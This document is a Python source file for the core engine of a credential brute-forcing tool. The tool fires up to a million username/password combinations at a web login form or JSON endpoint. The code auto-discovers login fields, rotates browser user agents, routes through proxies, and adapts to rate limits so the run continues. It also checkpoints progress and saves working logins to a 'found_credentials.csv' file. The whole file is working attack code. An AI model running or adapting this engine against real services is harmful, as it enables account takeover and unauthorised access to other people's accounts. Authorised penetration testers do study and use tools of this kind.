"""Async attempt engine: concurrency, rate limiting, backoff, resume.

Key behaviours
--------------
* Runs ``max_tries`` combos (default 1,000,000) and never stops early
  unless ``stop_on_first`` successes have been found or SIGINT/SIGTERM.
* Combos come from a lazy generator; only ``4 * concurrency`` are held
  at any time, so memory stays flat regardless of run length.
* Every batch of ``4 * concurrency`` combos is checkpointed atomically
  and appended to CSV/JSONL files immediately — nothing is lost on a
  crash, kill or reboot.
* 5xx/timeouts back off exponentially with jitter; 429 honours
  Retry-After and shrinks concurrency after repeated hits.
"""

from __future__ import annotations

import asyncio
import csv
import itertools
import json
import logging
import random
import signal
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, Optional, Tuple

from . import discovery as disc
from .checkpoint import Checkpoint
from .classifier import Verdict, classify
from .generators import iter_combos
from .ui import Stats, make_reporter
from .web import WebDashboard

log = logging.getLogger("brute_scan")

USER_AGENTS = (
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
)


@dataclass
class Config:
    """Everything the engine needs; built by the CLI or tests."""

    url: str
    endpoint: str = ""
    mode: str = "auto"               # form | json | auto
    user_field: str = ""
    pass_field: str = ""
    concurrency: int = 8
    delay: float = 0.0               # seconds between attempts per worker
    timeout: float = 10.0
    max_tries: int = 1_000_000
    stop_on_first: int = 0           # 0 = never stop on success
    users_file: str = ""
    passes_file: str = ""
    proxy: str = ""
    resume: bool = False
    dry_run: bool = False
    output_dir: str = "output"
    web: bool = False
    web_port: int = 8765
    ua_rotate: bool = True
    log_level: str = "INFO"
    max_retries: int = 3
    batch_factor: int = 4
    backend: str = "auto"            # auto | aiohttp | stdlib
    use_rich: bool = True
    failure_marker: str = ""
    success_marker: str = ""


@dataclass
class Result:
    """Outcome of one credential pair."""

    user: str
    password: str
    verdict: Verdict
    status: int = 0
    final_url: str = ""
    error: str = ""
    ts: float = field(default_factory=time.time)


# --------------------------------------------------------------------------
# HTTP backends
# --------------------------------------------------------------------------
class Backend:
    """Minimal async HTTP interface used by the engine."""

    async def request(self, method: str, url: str, body: bytes, ctype: str,
                      headers: Dict[str, str], timeout: float) -> Tuple[int, str, str]:
        raise NotImplementedError

    async def close(self) -> None:
        return None


class AiohttpBackend(Backend):
    """Preferred backend: one pooled aiohttp session (keeps RAM low)."""

    def __init__(self, concurrency: int = 8, proxy: str = ""):
        import aiohttp  # imported lazily so the module works without it
        self._aiohttp = aiohttp
        self._proxy = proxy or None
        self._session: Optional[Any] = None
        self._concurrency = max(1, concurrency)

    async def _get_session(self):
        if self._session is None:
            self._session = self._aiohttp.ClientSession(
                connector=self._aiohttp.TCPConnector(limit=self._concurrency),
                trust_env=True,
            )
        return self._session

    async def request(self, method: str, url: str, body: bytes, ctype: str,
                      headers: Dict[str, str], timeout: float) -> Tuple[int, str, str]:
        session = await self._get_session()
        hdrs = dict(headers)
        if body:
            hdrs["Content-Type"] = ctype
        to = self._aiohttp.ClientTimeout(total=timeout)
        kwargs: Dict[str, Any] = {"headers": hdrs, "timeout": to,
                                  "allow_redirects": True}
        if body:
            kwargs["data"] = body
        if self._proxy:
            kwargs["proxy"] = self._proxy
        async with session.request(method, url, **kwargs) as resp:
            raw = await resp.read()
            text = raw.decode("utf-8", errors="replace")
            return resp.status, text, str(resp.url)

    async def close(self) -> None:
        if self._session is not None:
            await self._session.close()
            self._session = None


class StdlibBackend(Backend):
    """Zero-dependency fallback using urllib in a worker thread."""

    def __init__(self, proxy: str = ""):
        import urllib.request
        self._urllib = urllib.request
        handlers = []
        if proxy:
            handlers.append(urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy}))
        self._opener = urllib.request.build_opener(*handlers)

    def _do(self, method: str, url: str, body: bytes, ctype: str,
            headers: Dict[str, str], timeout: float):
        req = self._urllib.Request(url, data=body or None, method=method)
        for k, v in headers.items():
            req.add_header(k, v)
        if body:
            req.add_header("Content-Type", ctype)
        try:
            with self._opener.open(req, timeout=timeout) as resp:
                raw = resp.read()
                return resp.status, raw.decode("utf-8", errors="replace"), resp.geturl()
        except self._urllib.HTTPError as e:
            raw = e.read()
            return e.code, raw.decode("utf-8", errors="replace"), str(e.geturl())

    async def request(self, method: str, url: str, body: bytes, ctype: str,
                      headers: Dict[str, str], timeout: float) -> Tuple[int, str, str]:
        loop = asyncio.get_running_loop()
        return await loop.run_in_executor(
            None, self._do, method, url, body, ctype, headers, timeout)


def make_backend(cfg: Config) -> Backend:
    """Aiohttp when importable and requested, otherwise stdlib."""
    if cfg.backend in ("auto", "aiohttp"):
        try:
            return AiohttpBackend(cfg.concurrency, cfg.proxy)
        except Exception:  # aiohttp not installed -> graceful fallback
            log.warning("aiohttp unavailable; using stdlib backend")
    return StdlibBackend(cfg.proxy)


# --------------------------------------------------------------------------
# Adaptive concurrency gate + output writers
# --------------------------------------------------------------------------
class Gate:
    """Semaphore whose limit can shrink at runtime (auto-throttle)."""

    def __init__(self, limit: int):
        self.limit = max(1, limit)
        self._active = 0
        self._cond: Optional[asyncio.Condition] = None

    async def acquire(self) -> None:
        if self._cond is None:
            self._cond = asyncio.Condition()
        async with self._cond:
            while self._active >= self.limit:
                await self._cond.wait()
            self._active += 1

    async def release(self) -> None:
        async with self._cond:
            self._active -= 1
            self._cond.notify_all()

    def shrink(self) -> int:
        self.limit = max(1, self.limit // 2)
        return self.limit


class OutputWriter:
    """Incremental CSV/JSONL writers — every result is flushed at once."""

    def __init__(self, out_dir: Path, resume: bool):
        out_dir.mkdir(parents=True, exist_ok=True)
        mode = "a" if resume else "w"
        self.found_path = out_dir / "found_credentials.csv"
        self.review_path = out_dir / "needs_review.csv"
        self.jsonl_path = out_dir / "results.jsonl"
        new_file = not self.found_path.exists() or not resume
        self._found = open(self.found_path, mode, newline="", encoding="utf-8")
        self._review = open(self.review_path, mode, newline="", encoding="utf-8")
        self._jsonl = open(self.jsonl_path, mode, encoding="utf-8")
        self._fw = csv.writer(self._found)
        self._rw = csv.writer(self._review)
        if new_file:
            hdr = ["timestamp", "user", "password", "verdict", "status",
                   "final_url", "note"]
            self._fw.writerow(hdr)
            self._rw.writerow(hdr)

    def write(self, r: Result, index: int) -> None:
        ts = time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime(r.ts))
        if r.verdict is Verdict.SUCCESS:
            self._fw.writerow([ts, r.user, r.password, r.verdict.value,
                               r.status, r.final_url, "valid login"])
            self._found.flush()
        elif r.verdict is Verdict.UNKNOWN or r.error:
            self._rw.writerow([ts, r.user, r.password, r.verdict.value,
                               r.status, r.final_url, r.error or "ambiguous"])
            self._review.flush()
        self._jsonl.write(json.dumps({
            "i": index, "ts": r.ts, "u": r.user, "p": r.password,
            "v": r.verdict.value, "s": r.status,
            "e": r.error or None,
        }, separators=(",", ":")) + "\n")
        self._jsonl.flush()

    def close(self) -> None:
        for fh in (self._found, self._review, self._jsonl):
            try:
                fh.close()
            except Exception:
                pass


# --------------------------------------------------------------------------
# Engine
# --------------------------------------------------------------------------
class Engine:
    """Runs the attempt loop end-to-end and returns a summary dict."""

    def __init__(self, cfg: Config):
        self.cfg = cfg
        self.out_dir = Path(cfg.output_dir)
        self.stats = Stats(total=cfg.max_tries)
        self.stop_event = asyncio.Event()
        self._stop_flag = False   # thread-safe fallback (Windows signals)
        self._gate: Optional[Gate] = None
        self._backend: Optional[Backend] = None
        self._writer: Optional[OutputWriter] = None
        self._ckpt: Optional[Checkpoint] = None
        self._throttle_events = 0
        self._rate_429 = 0
        self._endpoint = ""
        self._mode = ""
        self._user_field = ""
        self._pass_field = ""
        self._reporters = []
        self._web: Optional[WebDashboard] = None
        self._success_seen = 0

    # ------------------------------------------------------------- discovery
    async def _resolve_target(self) -> None:
        cfg = self.cfg
        endpoint = cfg.endpoint
        mode = cfg.mode
        user_field = cfg.user_field
        pass_field = cfg.pass_field
        if mode == "auto" or not endpoint or not user_field or not pass_field:
            try:
                found = await disc.discover_remote(cfg.url, timeout=min(cfg.timeout, 15.0),
                                                   proxy=cfg.proxy)
                if not endpoint:
                    endpoint = found.endpoint
                if mode == "auto":
                    mode = found.mode
                if not user_field:
                    user_field = found.user_field
                if not pass_field:
                    pass_field = found.pass_field
                for n in found.notes:
                    log.info("discovery: %s", n)
            except Exception as e:  # discovery must never kill the run
                log.warning("discovery failed (%s); falling back to URL/form", e)
                endpoint = endpoint or cfg.url
                mode = "form" if mode == "auto" else mode
                user_field = user_field or "username"
                pass_field = pass_field or "password"
        self._endpoint = disc.normalize_endpoint(cfg.url, endpoint)
        self._mode = "form" if mode == "auto" else mode
        self._user_field = user_field or "username"
        self._pass_field = pass_field or "password"

    def _payload(self, user: str, password: str) -> Tuple[bytes, str]:
        if self._mode == "json":
            return (json.dumps({self._user_field: user,
                                self._pass_field: password}).encode("utf-8"),
                    "application/json")
        from urllib.parse import urlencode
        return (urlencode({self._user_field: user,
                           self._pass_field: password}).encode("utf-8"),
                "application/x-www-form-urlencoded")

    def _headers(self, n: int = 0) -> Dict[str, str]:
        cfg = self.cfg
        if cfg.ua_rotate:
            ua = USER_AGENTS[n % len(USER_AGENTS)]
        else:
            ua = USER_AGENTS[0]
        return {
            "User-Agent": ua,
            "Accept": "application/json, text/html;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive",
            "X-Requested-With": "XMLHttpRequest",
        }

    # --------------------------------------------------------------- attempt
    async def _attempt(self, user: str, password: str, seq: int) -> Result:
        cfg = self.cfg
        backend = self._backend
        body, ctype = self._payload(user, password)
        headers = self._headers(seq if cfg.ua_rotate else 0)
        last_err = ""
        for attempt in range(cfg.max_retries + 1):
            if cfg.delay > 0:
                await asyncio.sleep(cfg.delay)
            try:
                status, text, final_url = await backend.request(
                    "POST", self._endpoint, body, ctype, headers, cfg.timeout)
            except asyncio.CancelledError:
                raise
            except Exception as e:
                last_err = f"{type(e).__name__}: {e}"
                if attempt < cfg.max_retries:
                    await self._backoff(attempt, reason=last_err)
                    continue
                log.debug("attempt failed %s/%s: %s", user, password, last_err)
                return Result(user, password, Verdict.UNKNOWN, 0, "", last_err)

            # 429: honour Retry-After, then retry.
            if status == 429:
                self._rate_429 += 1
                wait = self._retry_after(text, headers)
                log.warning("HTTP 429 (#%d): sleeping %.2fs", self._rate_429, wait)
                if self._rate_429 >= 3 and self._gate is not None:
                    new_limit = self._gate.shrink()
                    cfg.delay = min(5.0, max(0.25, cfg.delay * 2))
                    log.warning("throttling: concurrency -> %d, delay -> %.2fs",
                                new_limit, cfg.delay)
                if attempt < cfg.max_retries:
                    await asyncio.sleep(wait)
                    continue
                return Result(user, password, Verdict.UNKNOWN, status, final_url,
                              "rate limited (429)")

            # 5xx: exponential backoff with jitter, then retry.
            if 500 <= status < 600:
                last_err = f"HTTP {status}"
                if attempt < cfg.max_retries:
                    await self._backoff(attempt, reason=last_err)
                    continue
                return Result(user, password, Verdict.UNKNOWN, status,
                              final_url, last_err)

            self._rate_429 = 0
            verdict = classify(
                status, text, final_url, cfg.url, self._endpoint,
                success_markers=[cfg.success_marker] if cfg.success_marker else [],
                failure_markers=[cfg.failure_marker] if cfg.failure_marker else [],
            )
            return Result(user, password, verdict, status, final_url)

        return Result(user, password, Verdict.UNKNOWN, 0, "", last_err or "retries exhausted")

    async def _backoff(self, attempt: int, reason: str = "") -> None:
        cfg = self.cfg
        base = min(8.0, 0.5 * (2 ** attempt))
        wait = base + random.uniform(0, base / 2)
        log.debug("backoff %.2fs (attempt %d, %s)", wait, attempt, reason)
        await asyncio.sleep(wait)

    @staticmethod
    def _retry_after(text: str, headers: Dict[str, str]) -> float:
        """Retry-After seconds from body JSON if present, else default."""
        try:
            data = json.loads(text)
            if isinstance(data, dict):
                for k in ("retry_after", "retryAfter", "wait"):
                    if k in data:
                        return min(30.0, max(0.1, float(data[k])))
        except (ValueError, TypeError, AttributeError):
            pass
        return 1.0

    # ------------------------------------------------------------------- run
    async def run(self) -> Dict[str, Any]:
        cfg = self.cfg
        self.out_dir.mkdir(parents=True, exist_ok=True)
        await self._resolve_target()

        # Dry run: show resolved target + first 25 combos, zero POSTs.
        if cfg.dry_run:
            combos = list(itertools.islice(
                iter_combos(cfg.users_file or None, cfg.passes_file or None), 25))
            info = {
                "target_url": cfg.url, "endpoint": self._endpoint,
                "mode": self._mode, "user_field": self._user_field,
                "pass_field": self._pass_field,
                "concurrency": cfg.concurrency, "delay": cfg.delay,
                "timeout": cfg.timeout, "max_tries": cfg.max_tries,
                "users_file": cfg.users_file or "(built-in)",
                "passes_file": cfg.passes_file or "(built-in)",
                "first_25": combos, "dry_run": True,
            }
            print(json.dumps(info, indent=2))
            return {"dry_run": True, **info}

        # Resume vs fresh.
        self._ckpt = Checkpoint(self.out_dir / "state.json",
                                meta={"url": cfg.url, "endpoint": self._endpoint})
        skip = 0
        if cfg.resume:
            skip = self._ckpt.load()
            log.info("resume: skipping %d already-tried combos", skip)
            self.stats.success = self._ckpt.success
            self.stats.fail = self._ckpt.fail
            self.stats.unknown = self._ckpt.unknown
            self.stats.errors = self._ckpt.errors
        self._writer = OutputWriter(self.out_dir, resume=cfg.resume and skip > 0)

        # Signal handling (SIGINT + SIGTERM -> graceful stop, exit 0).
        self._install_signals()

        # Rate-limiting gate + backend.
        self._gate = Gate(cfg.concurrency)
        self._backend = make_backend(cfg)
        log.info("target %s | mode=%s | fields=%s/%s | concurrency=%d",
                 self._endpoint, self._mode, self._user_field,
                 self._pass_field, cfg.concurrency)

        # UI + optional web dashboard.
        reporter = make_reporter(cfg.use_rich)
        self._reporters.append(reporter)
        reporter.start()
        if cfg.web:
            self._web = WebDashboard(self.stats, cfg.web_port)
            url = self._web.start()
            log.info("web dashboard: %s", url)
            print(f"web dashboard: {url}", flush=True)

        batch_size = max(1, cfg.batch_factor * cfg.concurrency)
        combo_iter = itertools.islice(
            iter_combos(cfg.users_file or None, cfg.passes_file or None), skip, None)
        self._ckpt.save()
        self.stats.started_at = time.time()

        attempted = skip
        batch_id = 0
        try:
            while not self._should_stop() and attempted < cfg.max_tries:
                batch = list(itertools.islice(combo_iter, batch_size))
                if not batch:
                    break
                if attempted + len(batch) > cfg.max_tries:
                    batch = batch[: cfg.max_tries - attempted]
                results = await self._run_batch(batch, attempted, batch_id)
                attempted += len(results)
                batch_id += 1
                # Persist + checkpoint after every batch.
                deltas = {"success": 0, "fail": 0, "unknown": 0, "errors": 0, "done": 0}
                for idx, r in enumerate(results):
                    self._record(r, attempted - len(results) + idx, deltas)
                self._ckpt.complete_batch(batch_id - 1, len(results), deltas)
                self._ckpt.save()
                reporter.update(self.stats)
                await asyncio.sleep(0)  # let signals/other tasks breathe
        except asyncio.CancelledError:
            log.warning("cancelled; saving checkpoint")
            raise
        finally:
            await self._finalize(reporter)
        return self._summary(attempted)

    def _should_stop(self) -> bool:
        cfg = self.cfg
        if self.stop_event.is_set() or self._stop_flag:
            return True
        if cfg.stop_on_first and self.stats.success >= cfg.stop_on_first:
            log.info("stop-on-first: %d success(es) found", self.stats.success)
            return True
        return False

    async def _run_batch(self, batch, base_index: int, batch_id: int):
        """Attempt every combo in a batch concurrently through the gate."""
        cfg = self.cfg
        results: list = [None] * len(batch)

        async def worker(i: int, user: str, password: str):
            await self._gate.acquire()
            try:
                r = await self._attempt(user, password, base_index + i)
            finally:
                await self._gate.release()
            results[i] = r

        tasks = [asyncio.create_task(worker(i, u, p))
                 for i, (u, p) in enumerate(batch)]
        try:
            await asyncio.gather(*tasks)
        except asyncio.CancelledError:
            for t in tasks:
                t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
            raise
        return [r for r in results if r is not None]

    def _record(self, r: Result, index: int, deltas: dict) -> None:
        self._writer.write(r, index)
        if r.error:
            self.stats.errors += 1
            deltas["errors"] += 1
        elif r.verdict is Verdict.SUCCESS:
            self.stats.success += 1
            deltas["success"] += 1
            self._success_seen += 1
            log.info("SUCCESS: %s / %s (HTTP %d)", r.user, r.password, r.status)
        elif r.verdict is Verdict.FAIL:
            self.stats.fail += 1
            deltas["fail"] += 1
        else:
            self.stats.unknown += 1
            deltas["unknown"] += 1
        deltas["done"] += 1
        self.stats.tick()

    def _install_signals(self) -> None:
        loop = asyncio.get_running_loop()
        self._stop_flag = False

        def _graceful(*_a):
            log.warning("signal received; finishing current batch then saving")
            self.stop_event.set()

        for sig in (signal.SIGINT, getattr(signal, "SIGTERM", None)):
            if sig is None:
                continue
            try:
                loop.add_signal_handler(sig, _graceful)
            except (NotImplementedError, RuntimeError):
                # Windows: fall back to a plain handler setting a flag.
                def _fallback(_s, _f, _graceful=_graceful):
                    self._stop_flag = True
                    _graceful()
                try:
                    signal.signal(sig, _fallback)
                except (ValueError, OSError):
                    pass

    async def _finalize(self, reporter) -> None:
        try:
            if self._ckpt is not None:
                self._ckpt.save()
        except Exception as e:
            log.warning("checkpoint save failed: %s", e)
        try:
            if self._backend is not None:
                await self._backend.close()
        except Exception:
            pass
        if self._web is not None:
            self._web.stop()
        try:
            reporter.stop(self.stats)
        except Exception:
            pass
        if self._writer is not None:
            self._writer.close()
        try:
            summary = self._summary(self.stats.done)
            with open(self.out_dir / "summary.json", "w", encoding="utf-8") as fh:
                json.dump(summary, fh, indent=2)
        except Exception:
            pass

    def _summary(self, attempted: int) -> Dict[str, Any]:
        st = self.stats
        return {
            "endpoint": self._endpoint,
            "mode": self._mode,
            "attempted": st.done,
            "total_target": self.cfg.max_tries,
            "success": st.success,
            "fail": st.fail,
            "unknown": st.unknown,
            "errors": st.errors,
            "elapsed_sec": round(st.elapsed, 2),
            "rate_per_sec": round(st.rate, 2),
            "stopped_early": bool(self.stop_event.is_set() or self._stop_flag
                                  or (self.cfg.stop_on_first and st.success >= self.cfg.stop_on_first)),
            "output_dir": str(self.out_dir),
        }


async def run_engine(cfg: Config) -> Dict[str, Any]:
    """Entry point used by the CLI and tests."""
    return await Engine(cfg).run()
